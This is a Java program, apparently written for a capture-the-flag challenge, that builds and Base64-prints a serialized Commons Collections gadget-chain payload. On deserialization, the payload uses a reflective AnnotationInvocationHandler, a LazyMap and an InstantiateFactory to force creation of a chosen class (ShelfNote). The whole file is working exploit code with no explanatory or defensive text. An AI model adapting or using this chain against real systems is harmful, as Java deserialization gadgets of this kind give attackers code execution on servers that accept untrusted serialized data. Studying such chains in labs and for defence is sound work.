import java.io.*;
import java.lang.reflect.*;
import java.util.*;
import java.util.Base64;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.map.LazyMap;
import ctf.blueshark.book.ShelfNote;

public class MakeCC1 {
  static InvocationHandler aih(Map m) throws Exception {
    Class<?> c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
    Constructor<?> ct = c.getDeclaredConstructor(Class.class, Map.class);
    ct.setAccessible(true);
    return (InvocationHandler) ct.newInstance(Override.class, m);
  }
  public static void main(String[] args) throws Exception {
    Transformer t = new FactoryTransformer(new InstantiateFactory(ShelfNote.class));
    Map lazy = LazyMap.decorate(new HashMap(), t);
    InvocationHandler h = (InvocationHandler) aih(lazy);
    Map proxy = (Map) Proxy.newProxyInstance(Map.class.getClassLoader(), new Class[]{Map.class}, h);
    InvocationHandler outer = aih(proxy);
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    try (ObjectOutputStream o = new ObjectOutputStream(b)) { o.writeObject(outer); }
    System.out.print(Base64.getEncoder().encodeToString(b.toByteArray()));
  }
}
